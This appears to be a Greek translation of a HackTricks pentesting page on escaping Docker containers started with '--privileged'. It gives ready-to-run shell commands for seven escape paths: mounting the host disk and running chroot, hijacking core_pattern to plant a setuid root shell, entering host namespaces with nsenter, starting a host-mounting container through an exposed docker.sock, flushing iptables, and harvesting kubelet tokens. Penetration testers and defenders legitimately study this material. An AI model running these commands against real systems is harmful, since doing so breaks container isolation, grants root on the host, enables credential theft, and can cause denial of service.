# <span class="translation-source-anchor" id="escaping-from---privileged-containers"></span>Διαφυγή από κοντέινερ `--privileged`

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Επισκόπηση

Ένα κοντέινερ που εκκινείται με `--privileged` δεν είναι το ίδιο με ένα κανονικό κοντέινερ στο οποίο έχουν προστεθεί μία ή δύο επιπλέον άδειες. Στην πράξη, το `--privileged` αφαιρεί ή αποδυναμώνει αρκετές από τις προεπιλεγμένες προστασίες του περιβάλλοντος εκτέλεσης, οι οποίες συνήθως κρατούν το φορτίο εργασίας μακριά από επικίνδυνους πόρους του κεντρικού υπολογιστή. Το ακριβές αποτέλεσμα εξακολουθεί να εξαρτάται από το περιβάλλον εκτέλεσης και τον κεντρικό υπολογιστή, αλλά στο Docker το συνηθισμένο αποτέλεσμα είναι το εξής:

- χορηγούνται όλες οι δυνατότητες
- καταργούνται οι περιορισμοί του cgroup συσκευών
- πολλά συστήματα αρχείων του πυρήνα παύουν να προσαρτώνται μόνο για ανάγνωση
- εξαφανίζονται οι προεπιλεγμένες διαδρομές procfs που έχουν καλυφθεί
- απενεργοποιείται το φιλτράρισμα seccomp
- απενεργοποιείται ο περιορισμός του AppArmor
- απενεργοποιείται η απομόνωση SELinux ή αντικαθίσταται από μια πολύ ευρύτερη ετικέτα

Η σημαντική συνέπεια είναι ότι ένα προνομιούχο κοντέινερ συνήθως **δεν** χρειάζεται κάποια περίπλοκη ευπάθεια του πυρήνα. Σε πολλές περιπτώσεις μπορεί απλώς να αλληλεπιδράσει απευθείας με συσκευές του κεντρικού υπολογιστή, συστήματα αρχείων του πυρήνα που σχετίζονται με τον κεντρικό υπολογιστή ή διεπαφές του περιβάλλοντος εκτέλεσης και, στη συνέχεια, να μεταβεί σε ένα κέλυφος του κεντρικού υπολογιστή.

## <span class="translation-source-anchor" id="what---privileged-does-not-automatically-change"></span>Τι δεν αλλάζει αυτόματα το `--privileged`

Το `--privileged` **δεν** συνδέει αυτόματα το κοντέινερ με τους χώρους ονομάτων PID, δικτύου, IPC ή UTS του κεντρικού υπολογιστή. Ένα προνομιούχο κοντέινερ μπορεί να εξακολουθεί να έχει ιδιωτικούς χώρους ονομάτων. Αυτό σημαίνει ότι ορισμένες αλυσίδες διαφυγής απαιτούν μια πρόσθετη συνθήκη, όπως:

- μια προσάρτηση bind του κεντρικού υπολογιστή
- κοινή χρήση PID με τον κεντρικό υπολογιστή
- δικτύωση μέσω του κεντρικού υπολογιστή
- ορατές συσκευές του κεντρικού υπολογιστή
- εγγράψιμες διεπαφές proc/sys

Αυτές οι συνθήκες συχνά ικανοποιούνται εύκολα σε πραγματικές εσφαλμένες ρυθμίσεις, αλλά εννοιολογικά είναι διαφορετικές από το ίδιο το `--privileged`.

## <span class="translation-source-anchor" id="escape-paths"></span>Διαδρομές διαφυγής

### <span class="translation-source-anchor" id="1-mount-the-host-disk-through-exposed-devices"></span>1. Προσάρτηση του δίσκου του κεντρικού υπολογιστή μέσω εκτεθειμένων συσκευών

Ένα προνομιούχο κοντέινερ συνήθως βλέπει πολύ περισσότερους κόμβους συσκευών κάτω από το `/dev`. Αν είναι ορατή η συσκευή μπλοκ του κεντρικού υπολογιστή, η απλούστερη διαφυγή είναι να την προσαρτήσετε και να εκτελέσετε `chroot` στο σύστημα αρχείων του κεντρικού υπολογιστή:

```bash
ls -l /dev/sd* /dev/vd* /dev/nvme* 2>/dev/null
mkdir -p /mnt/hostdisk
mount /dev/sda1 /mnt/hostdisk 2>/dev/null || mount /dev/vda1 /mnt/hostdisk 2>/dev/null
ls -la /mnt/hostdisk
chroot /mnt/hostdisk /bin/bash 2>/dev/null
```

Αν το ριζικό διαμέρισμα δεν είναι προφανές, απαριθμήστε πρώτα τη διάταξη των block συσκευών:

```bash
fdisk -l 2>/dev/null
blkid 2>/dev/null
debugfs /dev/sda1 2>/dev/null
```

Αν η πρακτική λύση είναι να τοποθετήσετε ένα βοηθητικό πρόγραμμα setuid σε ένα εγγράψιμο σημείο προσάρτησης του κεντρικού συστήματος αντί να χρησιμοποιήσετε το `chroot`, θυμηθείτε ότι δεν υποστηρίζουν όλα τα συστήματα αρχείων το bit setuid. Ένας γρήγορος έλεγχος δυνατοτήτων από την πλευρά του κεντρικού συστήματος είναι:

```bash
mount | grep -v "nosuid"
```

Αυτό είναι χρήσιμο, επειδή οι εγγράψιμες διαδρομές σε συστήματα αρχείων `nosuid` είναι πολύ λιγότερο ενδιαφέρουσες για κλασικές ροές εργασίας τύπου «απόθεσε ένα κέλυφος setuid και εκτέλεσέ το αργότερα».

Οι εξασθενημένες προστασίες που αξιοποιούνται εδώ είναι:

- πλήρης έκθεση συσκευών
- ευρείες δυνατότητες, ιδίως η `CAP_SYS_ADMIN`

Σχετικές σελίδες:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="2-mount-or-reuse-a-host-bind-mount-and-chroot"></span>2. Προσάρτηση ή επαναχρησιμοποίηση ενός bind mount του κεντρικού συστήματος και `chroot`

Αν το ριζικό σύστημα αρχείων του κεντρικού συστήματος είναι ήδη προσαρτημένο μέσα στο κοντέινερ ή αν το κοντέινερ μπορεί να δημιουργήσει τις απαραίτητες προσαρτήσεις επειδή εκτελείται με προνόμια, τότε ένα κέλυφος του κεντρικού συστήματος απέχει συχνά μόλις ένα `chroot`:

```bash
mount | grep -E ' /host| /mnt| /rootfs'
ls -la /host 2>/dev/null
chroot /host /bin/bash 2>/dev/null || /host/bin/bash -p
```

Αν δεν υπάρχει bind mount της ρίζας του κεντρικού συστήματος, αλλά ο χώρος αποθήκευσης του κεντρικού συστήματος είναι προσβάσιμος, δημιουργήστε ένα:

```bash
mkdir -p /tmp/host
mount --bind / /tmp/host
chroot /tmp/host /bin/bash 2>/dev/null
```

Αυτή η μέθοδος εκμεταλλεύεται:

- χαλαρούς περιορισμούς προσάρτησης
- πλήρεις δυνατότητες
- έλλειψη περιορισμού MAC

Σχετικές σελίδες:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/apparmor.md
{{#endref}}

{{#ref}}
protections/selinux.md
{{#endref}}

### <span class="translation-source-anchor" id="3-abuse-writable-procsys-or-sys"></span>3. Εκμετάλλευση εγγράψιμου `/proc/sys` ή `/sys`

Μία από τις σημαντικότερες συνέπειες του `--privileged` είναι ότι οι προστασίες των procfs και sysfs εξασθενούν σημαντικά. Αυτό μπορεί να εκθέσει διεπαφές του πυρήνα που αφορούν το κεντρικό σύστημα και κανονικά είναι καλυμμένες ή προσαρτημένες μόνο για ανάγνωση.

Κλασικό παράδειγμα είναι το `core_pattern`:<sup>[[1]](#references)</sup>

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

Άλλες διαδρομές υψηλής αξίας περιλαμβάνουν:

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50
```

Αυτή η μέθοδος εκμεταλλεύεται:

- διαδρομές που δεν είναι καλυμμένες
- διαδρομές συστήματος που δεν είναι προσαρτημένες μόνο για ανάγνωση

Σχετικές σελίδες:

{{#ref}}
protections/masked-paths.md
{{#endref}}

{{#ref}}
protections/read-only-paths.md
{{#endref}}

### <span class="translation-source-anchor" id="4-use-full-capabilities-for-mount--or-namespace-based-escape"></span>4. Χρήση πλήρων δυνατοτήτων για διαφυγή μέσω προσάρτησης ή χώρων ονομάτων

Ένα προνομιούχο κοντέινερ αποκτά τις δυνατότητες που συνήθως αφαιρούνται από τα τυπικά κοντέινερ, όπως `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE`, `CAP_SYS_MODULE`, `CAP_NET_ADMIN` και πολλές άλλες. Αυτό συχνά αρκεί για να μετατρέψει μια αρχική πρόσβαση στο σύστημα σε διαφυγή από τον host, μόλις υπάρχει διαθέσιμη κάποια άλλη επιφάνεια επίθεσης.

Ένα απλό παράδειγμα είναι η προσάρτηση πρόσθετων συστημάτων αρχείων και η είσοδος σε namespace:

```bash
capsh --print | grep cap_sys_admin
which nsenter
nsenter -t 1 -m -u -n -i -p sh 2>/dev/null || echo "host namespace entry blocked"
```

Αν γίνεται κοινή χρήση και του PID του host, το βήμα γίνεται ακόμη συντομότερο:

```bash
ps -ef | head -n 50
nsenter -t 1 -m -u -n -i -p /bin/bash
```

Αυτή η διαδρομή εκμεταλλεύεται:

- το προεπιλεγμένο σύνολο δυνατοτήτων του προνομιούχου κοντέινερ
- την προαιρετική κοινή χρήση του PID του host

Σχετικές σελίδες:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/pid-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="5-escape-through-runtime-sockets"></span>5. Διαφυγή μέσω socket του runtime

Ένα προνομιούχο κοντέινερ συχνά έχει ορατά δεδομένα κατάστασης ή socket του runtime του host. Αν είναι προσβάσιμο ένα socket του Docker, του containerd ή του CRI-O, η απλούστερη προσέγγιση είναι συχνά η χρήση του API του runtime για την εκκίνηση ενός δεύτερου κοντέινερ με πρόσβαση στον host:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
docker -H unix:///var/run/docker.sock run --rm -it -v /:/mnt ubuntu chroot /mnt bash 2>/dev/null
```

Για το containerd:

```bash
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
```

Αυτή η διαδρομή εκμεταλλεύεται:

- την έκθεση του προνομιούχου runtime
- προσαρτήσεις bind στον host που δημιουργούνται μέσω του ίδιου του runtime

Σχετικές σελίδες:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

### <span class="translation-source-anchor" id="6-remove-network-isolation-side-effects"></span>6. Άρση των παρενεργειών της απομόνωσης δικτύου

Το `--privileged` δεν εντάσσει από μόνο του το κοντέινερ στο namespace δικτύου του host, αλλά αν το κοντέινερ έχει επίσης `--network=host` ή άλλη πρόσβαση στο δίκτυο του host, ολόκληρη η στοίβα δικτύου μπορεί να τροποποιηθεί:

```bash
capsh --print | grep cap_net_admin
ip addr
ip route
iptables -S 2>/dev/null || nft list ruleset 2>/dev/null
ip link set lo down 2>/dev/null
iptables -F 2>/dev/null
```

Αυτό δεν οδηγεί πάντα απευθείας σε κέλυφος στον host, αλλά μπορεί να προκαλέσει άρνηση υπηρεσίας, υποκλοπή κίνησης ή πρόσβαση σε υπηρεσίες διαχείρισης που είναι διαθέσιμες μόνο μέσω loopback.

Σχετικές σελίδες:

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/namespaces/network-namespace.md
{{#endref}}

### <span class="translation-source-anchor" id="7-read-host-secrets-and-runtime-state"></span>7. Ανάγνωση μυστικών του host και δεδομένων κατάστασης του runtime

Ακόμη κι όταν δεν είναι άμεσα εφικτή μια καθαρή διαφυγή σε κέλυφος, τα προνομιούχα κοντέινερ συχνά έχουν αρκετή πρόσβαση ώστε να διαβάσουν μυστικά του host, την κατάσταση του kubelet, μεταδεδομένα του runtime και συστήματα αρχείων γειτονικών κοντέινερ:

```bash
find /var/lib /run /var/run -maxdepth 3 -type f 2>/dev/null | head -n 100
find /var/lib/kubelet -type f -name token 2>/dev/null | head -n 20
find /var/lib/containerd -type f 2>/dev/null | head -n 50
```

Αν το `/var` είναι προσαρτημένο από τον host ή οι κατάλογοι του runtime είναι ορατοί, αυτό μπορεί να αρκεί για πλευρική μετακίνηση ή κλοπή διαπιστευτηρίων cloud/Kubernetes, ακόμη και πριν αποκτηθεί κέλυφος στον host.

Σχετικές σελίδες:

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="checks"></span>Έλεγχοι

Σκοπός των παρακάτω εντολών είναι να επιβεβαιώσουν ποιες κατηγορίες διαφυγής από προνομιούχα κοντέινερ είναι άμεσα εφικτές.

```bash
capsh --print                                    # Confirm the expanded capability set
mount | grep -E '/proc|/sys| /host| /mnt'        # Check for dangerous kernel filesystems and host binds
ls -l /dev/sd* /dev/vd* /dev/nvme* 2>/dev/null   # Check for host block devices
grep Seccomp /proc/self/status                   # Confirm seccomp is disabled
cat /proc/self/attr/current 2>/dev/null          # Check whether AppArmor/SELinux confinement is gone
find / -maxdepth 3 -name '*.sock' 2>/dev/null    # Look for runtime sockets
```

Τι έχει ενδιαφέρον εδώ:

- ένα πλήρες σύνολο δυνατοτήτων, ειδικά η `CAP_SYS_ADMIN`
- εγγράψιμη έκθεση του proc/sys
- ορατές συσκευές του κεντρικού υπολογιστή
- απουσία περιορισμών seccomp και MAC
- υποδοχές χρόνου εκτέλεσης ή προσαρτημένα σημεία bind του ριζικού καταλόγου του host

Οποιοδήποτε από αυτά μπορεί να αρκεί για εκμετάλλευση μετά την αρχική παραβίαση. Πολλά μαζί συνήθως σημαίνουν ότι το κοντέινερ απέχει λειτουργικά μία ή δύο εντολές από την παραβίαση του κεντρικού υπολογιστή.

## <span class="translation-source-anchor" id="related-pages"></span>Σχετικές σελίδες

{{#ref}}
protections/capabilities.md
{{#endref}}

{{#ref}}
protections/seccomp.md
{{#endref}}

{{#ref}}
protections/apparmor.md
{{#endref}}

{{#ref}}
protections/selinux.md
{{#endref}}

{{#ref}}
protections/masked-paths.md
{{#endref}}

{{#ref}}
protections/read-only-paths.md
{{#endref}}

{{#ref}}
protections/namespaces/mount-namespace.md
{{#endref}}

{{#ref}}
protections/namespaces/pid-namespace.md
{{#endref}}

{{#ref}}
protections/namespaces/network-namespace.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Απόδραση από προνομιούχα κοντέινερ για πλάκα](https://pwning.systems/posts/escaping-containers-for-fun/)

{{#include ../../../banners/hacktricks-training.md}}
